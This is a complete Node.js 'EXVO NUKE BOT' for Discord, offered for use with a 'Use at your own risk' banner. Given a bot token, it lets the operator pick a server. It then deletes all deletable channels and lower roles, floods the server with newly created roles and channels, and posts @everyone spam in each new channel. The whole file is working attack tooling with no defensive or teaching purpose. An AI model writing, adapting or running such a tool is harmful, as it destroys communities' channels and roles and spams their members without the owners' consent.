const { Client, GatewayIntentBits, Events, PermissionsBitField, ChannelType } = require('discord.js');
const readline = require('readline');

// ASCII art "EXVO"
const banner = `
███████╗██╗  ██╗██╗   ██╗ ██████╗ 
██╔════╝╚██╗██╔╝██║   ██║██╔═══██╗
█████╗   ╚███╔╝ ██║   ██║██║   ██║
██╔══╝   ██╔██╗ ╚██╗ ██╔╝██║   ██║
███████╗██╔╝ ██╗ ╚████╔╝ ╚██████╔╝
╚══════╝╚═╝  ╚═╝  ╚═══╝   ╚═════╝ 
`;

// Colors
const darkPurple = '\x1b[38;5;55m';
const lightPurple = '\x1b[38;5;141m';
const yellow = '\x1b[33m';
const cyan = '\x1b[36m';
const red = '\x1b[31m';
const green = '\x1b[32m';
const reset = '\x1b[0m';

let client;
let rl;

function askQuestion(query) {
    return new Promise(resolve => rl.question(query, resolve));
}

// Sleep helper
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

// Run tasks with concurrency
async function runWithConcurrency(tasks, concurrency) {
    const queue = [...tasks];
    async function worker() {
        while (queue.length) {
            const task = queue.shift();
            if (task) await task();
        }
    }
    await Promise.all(Array(concurrency).fill().map(() => worker()));
}

// HSL to Hex with fallback
function hslToHex(h, s, l) {
    if (typeof h !== 'number' || isNaN(h)) return '#99AAB5';
    l /= 100;
    const a = s * Math.min(l, 1 - l) / 100;
    const f = n => {
        const k = (n + h / 30) % 12;
        const color = l - a * Math.max(Math.min(k - 3, 9 - k, 1), -1);
        return Math.round(255 * color).toString(16).padStart(2, '0');
    };
    return `#${f(0)}${f(8)}${f(4)}`;
}

// Select a guild
async function selectGuild() {
    const guilds = client.guilds.cache;
    if (guilds.size === 0) {
        console.log(red + 'Bot is not in any server.' + reset);
        return null;
    }

    console.clear();
    console.log(darkPurple + banner + reset);
    console.log(cyan + '=== Select Server for NUKE ===' + reset);
    
    const guildArray = Array.from(guilds.values());
    guildArray.forEach((guild, index) => {
        console.log(`${index + 1}) ${guild.name} (ID: ${guild.id}) - ${guild.memberCount} members`);
    });

    const input = await askQuestion(yellow + '\nEnter server number: ' + reset);
    const index = parseInt(input) - 1;
    if (isNaN(index) || index < 0 || index >= guildArray.length) {
        console.log(red + 'Invalid selection.' + reset);
        return null;
    }
    return guildArray[index];
}

// Main NUKE function
async function nukeServer(guild) {
    const botMember = await guild.members.fetchMe();
    if (!botMember.permissions.has(PermissionsBitField.Flags.ManageChannels) || 
        !botMember.permissions.has(PermissionsBitField.Flags.ManageRoles)) {
        console.log(red + '❌ Bot needs "Manage Channels" and "Manage Roles" permissions!' + reset);
        return false;
    }

    console.clear();
    console.log(darkPurple + banner + reset);
    console.log(red + `⚠️  NUKE INCOMING for ${guild.name} ⚠️` + reset);
    
    const roleBase = await askQuestion(yellow + 'Base role name (without " - EXVO"): ' + reset);
    const roleCountInput = await askQuestion(yellow + 'How many rainbow roles? ' + reset);
    const roleCount = parseInt(roleCountInput);
    if (isNaN(roleCount) || roleCount <= 0) {
        console.log(red + 'Invalid number.' + reset);
        return false;
    }

    const channelBase = await askQuestion(yellow + 'Base channel name: ' + reset);
    const channelCountInput = await askQuestion(yellow + 'How many channels? ' + reset);
    const channelCount = parseInt(channelCountInput);
    if (isNaN(channelCount) || channelCount <= 0) {
        console.log(red + 'Invalid number.' + reset);
        return false;
    }

    const messageText = await askQuestion(yellow + 'Message to send (@everyone allowed): ' + reset);

    console.log(cyan + '\n🔥 NUKE STARTING...' + reset);
    const startTime = Date.now();

    // --- DELETE CHANNELS ---
    console.log(yellow + '\nDeleting channels...' + reset);
    const channels = Array.from(guild.channels.cache.filter(c => c.deletable).values());
    let deletedChannels = 0;
    const deleteChannelTasks = channels.map(channel => async () => {
        try {
            await channel.delete('EXVO Nuke');
            deletedChannels++;
            if (deletedChannels % 10 === 0 || deletedChannels === channels.length) {
                process.stdout.write(`\rDeleted ${deletedChannels}/${channels.length} channels...`);
            }
        } catch (err) {}
        await sleep(200);
    });
    await runWithConcurrency(deleteChannelTasks, 5);
    console.log(green + `\n✅ Channels deleted: ${deletedChannels}` + reset);

    // --- DELETE ROLES ---
    console.log(yellow + '\nDeleting roles...' + reset);
    const everyoneRole = guild.roles.everyone;
    const deletableRoles = Array.from(guild.roles.cache.filter(r => 
        !r.managed && r.id !== everyoneRole.id && r.comparePositionTo(botMember.roles.highest) < 0
    ).values());
    let deletedRoles = 0;
    const deleteRoleTasks = deletableRoles.map(role => async () => {
        try {
            await role.delete('EXVO Nuke');
            deletedRoles++;
            if (deletedRoles % 10 === 0 || deletedRoles === deletableRoles.length) {
                process.stdout.write(`\rDeleted ${deletedRoles}/${deletableRoles.length} roles...`);
            }
        } catch (err) {}
        await sleep(200);
    });
    await runWithConcurrency(deleteRoleTasks, 5);
    console.log(green + `\n✅ Roles deleted: ${deletedRoles}` + reset);

// --- CREATE RAINBOW ROLES ---
console.log(cyan + '\nCreating rainbow roles...' + reset);
let createdRoles = 0;
const createRoleTasks = [];
for (let i = 0; i < roleCount; i++) {
    const idx = i;
    createRoleTasks.push(async () => {
        try {
            const hue = (idx * (360 / roleCount)) % 360;
            const hexColor = hslToHex(hue, 80, 60);
            let roleName = `${roleBase} - EXVO`;
            if (roleCount > 1) roleName = `${roleBase} (${idx+1}) - EXVO`;
            
            // Zkusíme obě varianty – `colors` i `color` (kvůli kompatibilitě)
            let role;
            try {
                role = await guild.roles.create({ 
                    name: roleName, 
                    colors: hexColor, 
                    reason: 'EXVO Nuke' 
                });
            } catch (e) {
                // Pokud selže s `colors`, zkusíme `color`
                role = await guild.roles.create({ 
                    name: roleName, 
                    color: hexColor, 
                    reason: 'EXVO Nuke' 
                });
            }
            
            createdRoles++;
            if (createdRoles % 10 === 0 || createdRoles === roleCount) {
                process.stdout.write(`\rCreated ${createdRoles}/${roleCount} roles...`);
            }
        } catch (err) {
            console.log(red + `\n❌ Failed to create role: ${err.message}` + reset);
        }
        await sleep(200);
    });
}
await runWithConcurrency(createRoleTasks, 3);
console.log(green + `\n✅ Roles created: ${createdRoles}` + reset);

    // --- CREATE CHANNELS AND SEND MESSAGES ---
    console.log(cyan + '\nCreating channels...' + reset);
    let createdChannels = 0;
    const createChannelTasks = [];
    for (let i = 0; i < channelCount; i++) {
        const idx = i;
        createChannelTasks.push(async () => {
            try {
                let channelName = channelBase;
                if (channelCount > 1) channelName = `${channelBase}-${idx+1}`;
                const newChannel = await guild.channels.create({
                    name: channelName,
                    type: ChannelType.GuildText,
                    reason: 'EXVO Nuke'
                });
                createdChannels++;
                if (createdChannels % 5 === 0 || createdChannels === channelCount) {
                    process.stdout.write(`\rCreated ${createdChannels}/${channelCount} channels...`);
                }
                await newChannel.send({ 
                    content: messageText, 
                    allowedMentions: { parse: ['everyone'] } 
                });
            } catch (err) {}
            await sleep(200);
        });
    }
    await runWithConcurrency(createChannelTasks, 5);
    console.log(green + `\n✅ Channels created: ${createdChannels}` + reset);

    const elapsed = ((Date.now() - startTime) / 1000).toFixed(1);
    console.log(green + `\n🎉 NUKE COMPLETED in ${elapsed}s!` + reset);
    return true;
}

// Main flow
async function startBot() {
    console.clear();
    console.log(darkPurple + banner + reset);
    console.log(lightPurple + 'EXVO NUKE BOT - Use at your own risk\n' + reset);

    rl = readline.createInterface({
        input: process.stdin,
        output: process.stdout
    });

    const token = await askQuestion(yellow + 'Bot token: ' + reset);
    if (!token || !token.trim()) {
        console.log(red + '❌ Token cannot be empty!' + reset);
        process.exit(1);
    }

    console.log('\n' + cyan + 'Connecting...' + reset);

    client = new Client({
        intents: [
            GatewayIntentBits.Guilds,
            GatewayIntentBits.GuildMessages,
            GatewayIntentBits.MessageContent
        ]
    });

    client.once(Events.ClientReady, async () => {
        console.log(green + `✅ Logged in as ${client.user.tag}` + reset);
        
        while (true) {
            const guild = await selectGuild();
            if (!guild) {
                const again = await askQuestion(yellow + 'Try again? (y/n): ' + reset);
                if (again.toLowerCase() !== 'y') break;
                continue;
            }
            
            const success = await nukeServer(guild);
            if (success) {
                const another = await askQuestion(yellow + '\nNuke another server? (y/n): ' + reset);
                if (another.toLowerCase() !== 'y') break;
            } else {
                const retry = await askQuestion(yellow + 'Nuke failed. Try again? (y/n): ' + reset);
                if (retry.toLowerCase() !== 'y') break;
            }
        }
        
        console.log(yellow + '\nShutting down...' + reset);
        await client.destroy();
        process.exit(0);
    });

    client.login(token.trim()).catch(err => {
        console.log(red + '❌ Login failed. Check token.' + reset);
        process.exit(1);
    });
}

startBot();